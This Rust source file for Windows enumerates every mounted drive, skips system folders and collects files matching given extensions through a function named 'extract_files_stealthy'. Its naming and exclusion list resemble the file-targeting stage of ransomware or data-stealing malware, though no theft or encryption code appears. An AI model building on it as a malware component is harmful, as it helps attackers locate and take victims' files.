use std::collections::VecDeque;
use std::ffi::OsStr;
use std::os::windows::ffi::OsStrExt;
use std::path::{Path, PathBuf};
use sysinfo::Disks;
use windows::Win32::Storage::FileSystem::*;
use windows::core::PCWSTR;

fn wide_to_string(buf: &[u16]) -> String {
    let len = buf.iter().position(|&c| c == 0).unwrap_or(buf.len());
    String::from_utf16_lossy(&buf[..len])
}

pub fn drive_roots() -> Vec<PathBuf> {
    Disks::new_with_refreshed_list()
        .list()
        .iter()
        .map(|d| d.mount_point().to_path_buf())
        .collect()
}

pub fn collect_roots() -> Vec<PathBuf> {
    drive_roots()
}

pub fn is_excluded_dir(p: &Path) -> bool {
    let excluded = [
        "windows",
        "program files",
        "program files (x86)",
        "programdata",
        "$recycle.bin",
        "system volume information",
        "recovery",
        "perflogs",
        "documents and settings",
    ];
    for component in p.components() {
        if let std::path::Component::Normal(name) = component {
            let name = name.to_string_lossy().to_lowercase();
            if excluded.contains(&name.as_str()) {
                return true;
            }
        }
    }
    false
}

fn is_directory(data: &WIN32_FIND_DATAW) -> bool {
    data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY.0 != 0
}

/// One directory open per call, filtering entries against every extension in
/// `ext`. Each `ext` entry must be a lowercase dotted suffix (`".txt"`).
pub fn extract_files_stealthy(ext: &[String], root: &Path) -> Vec<PathBuf> {
    let mut targets = Vec::new();
    let pattern = root.join("*");
    let wide_path: Vec<u16> = OsStr::new(&pattern)
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();

    unsafe {
        let mut data = WIN32_FIND_DATAW::default();
        let handle = match FindFirstFileExW(
            PCWSTR(wide_path.as_ptr()),
            FindExInfoBasic,
            &mut data as *mut _ as *mut _,
            FindExSearchNameMatch,
            None,
            FIND_FIRST_EX_FLAGS(0),
        ) {
            Ok(h) => h,
            Err(_) => return targets,
        };

        loop {
            if !is_directory(&data) {
                let name = wide_to_string(&data.cFileName);
                if name != "." && name != ".." {
                    let lower = name.to_lowercase();
                    let matched = ext.iter().any(|pat| {
                        // "*.txt" -> ".txt", ".txt" -> ".txt", "txt" -> "txt"
                        let suffix = pat.strip_prefix('*').unwrap_or(pat);
                        lower.ends_with(suffix)
                    });
                    if matched {
                        targets.push(root.join(name));
                    }
                }
            }
            if FindNextFileW(handle, &mut data).is_err() {
                break;
            }
        }
        let _ = FindClose(handle);
    }

    targets
}
fn subdirs(parent: &Path) -> Vec<PathBuf> {
    let mut dirs = Vec::new();
    let pattern = parent.join("*");
    let wide_path: Vec<u16> = OsStr::new(&pattern)
        .encode_wide()
        .chain(std::iter::once(0))
        .collect();

    unsafe {
        let mut data = WIN32_FIND_DATAW::default();
        let handle = match FindFirstFileExW(
            PCWSTR(wide_path.as_ptr()),
            FindExInfoBasic,
            &mut data as *mut _ as *mut _,
            FindExSearchNameMatch,
            None,
            FIND_FIRST_EX_FLAGS(0),
        ) {
            Ok(h) => h,
            Err(_) => return dirs,
        };

        loop {
            let name = wide_to_string(&data.cFileName);
            if name != "." && name != ".." && is_directory(&data) {
                dirs.push(parent.join(&name));
            }
            if FindNextFileW(handle, &mut data).is_err() {
                break;
            }
        }
        let _ = FindClose(handle);
    }

    dirs
}

/// Serial walk. Kept for callers that want one volume synchronously.
pub fn walk_volume(root: &Path, ext: Vec<String>) -> Vec<PathBuf> {
    let mut found = Vec::new();
    let mut queue: VecDeque<PathBuf> = VecDeque::new();
    queue.push_back(root.to_path_buf());

    while let Some(dir) = queue.pop_front() {
        if is_excluded_dir(&dir) {
            continue;
        }

        found.extend(extract_files_stealthy(&ext, &dir));

        for sub in subdirs(&dir) {
            queue.push_back(sub);
        }
    }

    found
}